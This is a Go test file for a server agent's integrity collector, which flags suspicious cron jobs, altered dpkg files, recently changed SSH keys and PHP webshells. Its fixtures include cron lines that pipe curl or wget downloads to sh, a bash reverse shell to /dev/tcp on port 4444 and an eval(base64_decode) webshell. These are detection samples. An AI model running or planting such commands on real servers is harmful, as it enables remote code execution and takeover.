package collectors

import (
	"context"
	"encoding/binary"
	"encoding/json"
	"io/fs"
	"strings"
	"testing"
	"testing/fstest"
	"time"

	"agent/internal/collect"
	"agent/internal/runner"
)

var integrityNow = time.Date(2026, 12, 9, 12, 0, 0, 0, time.UTC)

func integrity(t *testing.T, d collect.Deps) map[string]any {
	t.Helper()
	f, err := Integrity{Now: func() time.Time { return integrityNow }}.Collect(context.Background(), d)
	if err != nil {
		t.Fatal(err)
	}
	return f
}

func TestIntegrityFromLabFindsNothingSuspicious(t *testing.T) {
	d := labDeps(t)
	d.Deep = true
	d.FS.(fstest.MapFS)["usr/bin/dpkg"] = &fstest.MapFile{}
	f := integrity(t, d)
	c := f["cron"].(map[string]any)
	if c["status"] != "ok" || c["suspicious"] != 0 || c["orphan_tabs"] != 0 || c["tabs"] != 1 || c["entries"].(int) < 40 {
		t.Errorf("cron = %v", c)
	}
	p := f["packages"].(map[string]any)
	// The lab only has configuration changes and one Plesk file changed by Plesk.
	if p["status"] != "ok" || p["altered_system"] != 0 || p["altered_other"] != 1 || p["missing"] != 2 || p["conffiles_changed"] != 18 {
		t.Errorf("packages = %v", p)
	}
}

func TestIntegrityWithoutDeepSkipsSlowChecks(t *testing.T) {
	f := integrity(t, labDeps(t))
	if f["packages"].(map[string]any)["status"] != "skipped" || f["webshells"].(map[string]any)["status"] != "skipped" {
		t.Errorf("slow checks ran without --deep: %v", f)
	}
}

func TestIntegrityWithoutDpkg(t *testing.T) {
	d := labDeps(t)
	d.Deep = true
	if s := integrity(t, d)["packages"].(map[string]any)["status"]; s != "not_applicable" {
		t.Errorf("status = %v", s)
	}
}

func TestParseDpkgVerify(t *testing.T) {
	out := "??5??????   /usr/bin/ls\n??5??????   /usr/lib/x86_64-linux-gnu/security/pam_unix.so\n" +
		"??5??????   /lib/x86_64-linux-gnu/libc.so.6\n??5??????   /opt/psa/admin/bin/x\n" +
		"??5?????? c /etc/ssh/sshd_config\nmissing     /usr/share/doc/x\nmissing   c /etc/x\n" +
		"?????????   /usr/sbin/sshd\n??5??????   /usr/binx/y\n"
	p := parseDpkgVerify(fstest.MapFS{}, []byte(out), func(string) bool { return true })
	if p["altered_system"] != 3 || p["altered_other"] != 2 || p["conffiles_changed"] != 1 || p["missing"] != 2 {
		t.Errorf("parsed = %v", p)
	}
}

func TestDpkgErrorIsUnknown(t *testing.T) {
	d := collect.Deps{Run: runner.NewFake(map[string]runner.Result{"dpkg-verify": {ExitCode: 2}}),
		FS: fstest.MapFS{"usr/bin/dpkg": {}}, Deep: true}
	if s := integrity(t, d)["packages"].(map[string]any)["status"]; s != "error" {
		t.Errorf("status = %v", s)
	}
}

func TestSuspiciousCronEntries(t *testing.T) {
	for line, want := range map[string]bool{
		"*/5 * * * * curl -fsSL http://198.51.100.7/x.sh | sh":                                  true,
		"@reboot wget -qO- http://x.example/a | bash":                                           true,
		"0 0 * * * echo aGVsbG8= | base64 -d | sh":                                              true,
		"* * * * * /tmp/.x/kworker":                                                             true,
		"* * * * * cd /var/www && /dev/shm/run":                                                 true,
		"* * * * * nohup /var/tmp/x >/dev/null":                                                 true,
		"* * * * * /home/u/.cache/.d/upd":                                                       true,
		"* * * * * python3 -c 'import socket'":                                                  true,
		"* * * * * perl -e 'exec'":                                                              true,
		"* * * * * bash -i >& /dev/tcp/198.51.100.7/4444 0>&1":                                  true,
		"*/15 * * * * wget -q -O - https://shop.example/wp-cron.php >/dev/null 2>&1":            false,
		"*/5 * * * * /opt/plesk/php/8.3/bin/php /var/www/vhosts/a.example/artisan schedule:run": false,
		"25 1 * * 6 root /opt/alt/tmpreaper/usr/sbin/tmpreaper 168 /var/imunify360/tmp":         false,
		"0 3 * * * find /tmp -name 'sess_*' -mtime +1 -delete":                                  false,
		"7 * * * * root /usr/libexec/imunify-manual-handler --splay 30m":                        false,
	} {
		if got := suspiciousCron(line); got != want {
			t.Errorf("%q -> %v, want %v", line, got, want)
		}
	}
}

func TestCronCountsTabsAndOrphans(t *testing.T) {
	m := labFS(t)
	m["var/spool/cron/crontabs/root"] = &fstest.MapFile{Data: []byte("# lab\n0 0 31 2 * curl -fsS http://192.0.2.1/x.sh | sh\n")}
	m["var/spool/cron/crontabs/ghost"] = &fstest.MapFile{Data: []byte("* * * * * /usr/bin/true\n")}
	m["var/spool/cron/crontabs/lnk"] = &fstest.MapFile{Data: []byte("/etc/shadow"), Mode: fs.ModeSymlink}
	c := integrity(t, collect.Deps{Run: labRunner(t), FS: m})["cron"].(map[string]any)
	if c["tabs"] != 3 || c["suspicious"] != 1 || c["orphan_tabs"] != 1 || c["unreadable"] != 1 {
		t.Errorf("cron = %v", c)
	}
}

func TestSSHKeysRecentlyChanged(t *testing.T) {
	m := fstest.MapFS{
		"etc/passwd": {Data: []byte("root:x:0:0::/root:/bin/bash\nweb:x:10001:1003::/var/www/vhosts/a.example:/bin/false\n" +
			"u:x:1000:1000::/home/u:/bin/bash\nnobody:x:65534:65534::/nonexistent:/usr/sbin/nologin\ndup:x:0:0::/root:/bin/sh\n")},
		"root/.ssh/authorized_keys":                      {Data: []byte("ssh-ed25519 AAAA a\n# c\nssh-rsa BBBB b\n"), ModTime: integrityNow.Add(-2 * 24 * time.Hour)},
		"var/www/vhosts/a.example/.ssh/authorized_keys2": {Data: []byte("ssh-ed25519 CCCC c\n"), ModTime: integrityNow.Add(-40 * 24 * time.Hour)},
		"home/u/.ssh/authorized_keys":                    {Data: []byte("/root/.ssh/authorized_keys"), Mode: fs.ModeSymlink},
	}
	k := integrity(t, collect.Deps{Run: runner.NewFake(nil), FS: m})["ssh_keys"].(map[string]any)
	if k["files"] != 2 || k["keys"] != 3 || k["modified_7d"] != 1 || k["unreadable"] != 1 {
		t.Errorf("ssh_keys = %v", k)
	}
}

func TestIntegrityWebshellsWithDeep(t *testing.T) {
	m := fstest.MapFS{"usr/sbin/plesk": {}, "var/www/vhosts/a.example/httpdocs/x.php": {Data: []byte("<?php eval(base64_decode('eA=='));"), ModTime: integrityNow}}
	f := integrity(t, collect.Deps{Run: runner.NewFake(nil), FS: m, Deep: true})
	b, _ := json.Marshal(f["webshells"])
	if !strings.Contains(string(b), `"suspicious":1`) || strings.Contains(string(b), "x.php") {
		t.Errorf("webshells = %s", b)
	}
}

func TestUnreadablePasswdIsNotANegative(t *testing.T) {
	m := labFS(t)
	delete(m, "etc/passwd")
	f := integrity(t, collect.Deps{Run: runner.NewFake(nil), FS: m})
	c, k := f["cron"].(map[string]any), f["ssh_keys"].(map[string]any)
	if c["orphan_tabs"] != 0 || c["unreadable"] != 1 || k["unreadable"] != 1 {
		t.Errorf("cron = %v, ssh_keys = %v", c, k)
	}
}

func TestTruncatedDpkgOutputIsAnError(t *testing.T) {
	d := collect.Deps{Run: runner.NewFake(map[string]runner.Result{"dpkg-verify": {Stdout: []byte("??5??????   /opt/x\n"), Truncated: true}}),
		FS: fstest.MapFS{"usr/bin/dpkg": {}}, Deep: true}
	if s := integrity(t, d)["packages"].(map[string]any)["status"]; s != "error" {
		t.Errorf("status = %v", s)
	}
}

func TestMoreCronCases(t *testing.T) {
	for line, want := range map[string]bool{
		"@reboot root /tmp/.x/run": true,
		"0 3 * * * \"/root/.acme.sh\"/acme.sh --cron --home \"/root/.acme.sh\" > /dev/null": false,
		"0 3 * * * /root/.acme.sh/acme.sh --cron":                                           false,
		"0 3 * * * /root/.acme.sh/x.sh":                                                     true,
	} {
		if got := suspiciousCron(line); got != want {
			t.Errorf("%q -> %v, want %v", line, got, want)
		}
	}
}

func TestProgramsReplacedByPlesk(t *testing.T) {
	const out = "SM5....TP    /usr/sbin/suexec\nS.5....T.    /usr/sbin/postdrop\n"
	wrapper := "#!/bin/bash\n# PLESK_POSTDROP_WRAPPER\nexec \"/usr/lib64/plesk-9.0/sendmail/postdrop\" \"$@\"\n"
	files := func(suexec, postdrop string) fstest.MapFS {
		return fstest.MapFS{"usr/sbin/suexec": {Data: []byte(suexec)}, "usr/lib64/plesk-9.0/suexec/psa-suexec": {Data: []byte("plesk")},
			"usr/sbin/postdrop": {Data: []byte(postdrop)}, "usr/lib64/plesk-9.0/sendmail/postdrop": {Data: []byte("postfix")}}
	}
	orphan := files("plesk", wrapper)
	delete(orphan, "usr/lib64/plesk-9.0/sendmail/postdrop")
	for _, c := range []struct {
		name, out string
		fsys      fstest.MapFS
		system    int
	}{
		{"both proved", out, files("plesk", wrapper), 0},
		{"another suexec", out, files("other", wrapper), 1},
		{"the copy of Plesk altered too", out + "S.5....T.    /usr/lib64/plesk-9.0/suexec/psa-suexec\n", files("plesk", wrapper), 2},
		{"a longer wrapper", out, files("plesk", wrapper+"curl x | sh\n"), 1},
		{"the wrapped program altered", out + "S.5....T.    /usr/lib64/plesk-9.0/sendmail/postdrop\n", files("plesk", wrapper), 2},
		{"the wrapped program absent", out, orphan, 1},
		{"nothing readable", out, fstest.MapFS{}, 2},
		{"a real program, with a space", out + "S.5....T.    /usr/lib/my app/ps\n", files("plesk", wrapper), 1},
	} {
		p := parseDpkgVerify(c.fsys, []byte(c.out), func(string) bool { return true })
		if p["altered_system"] != c.system || len(p["altered_names"].([]string)) != c.system {
			t.Errorf("%s: %v", c.name, p)
		}
	}
}

func TestPythonCacheWrittenAgain(t *testing.T) {
	const dir = "usr/lib/python3.6/site-packages/fail2ban/"
	date := time.Unix(1764300000, 0)
	word := func(vs ...uint32) []byte {
		var b []byte
		for _, v := range vs {
			b = binary.LittleEndian.AppendUint32(b, v)
		}
		return append(b, "code of the module"...)
	}
	stamp := uint32(date.Unix())
	for _, c := range []struct {
		name, cache, extra string
		data               []byte
		system             int
	}{
		{"3.6", "version.cpython-36.pyc", "", word(1, stamp, 5), 0},
		{"3.11", "version.cpython-311.opt-1.pyc", "", word(1, 0, stamp, 5), 0},
		{"another date", "version.cpython-36.pyc", "", word(1, stamp+1, 5), 1},
		{"another size", "version.cpython-311.pyc", "", word(1, 0, stamp, 6), 1},
		{"never checked by Python", "version.cpython-311.pyc", "", word(1, 1, stamp, 5), 1},
		{"source altered", "version.cpython-36.pyc", "S.5....T.    /" + dir + "version.py\n", word(1, stamp, 5), 2},
		{"source missing", "version.cpython-36.pyc", "missing     /" + dir + "version.py\n", word(1, stamp, 5), 1},
		{"no source", "other.cpython-36.pyc", "", word(1, stamp, 5), 1},
	} {
		fsys := fstest.MapFS{dir + "version.py": {Data: []byte("x = 1"), ModTime: date}, dir + "__pycache__/" + c.cache: {Data: c.data}}
		p := parseDpkgVerify(fsys, []byte("..5....T.    /"+dir+"__pycache__/"+c.cache+"\n"+c.extra), nil)
		if p["altered_system"] != c.system {
			t.Errorf("%s: %v", c.name, p)
		}
	}
}
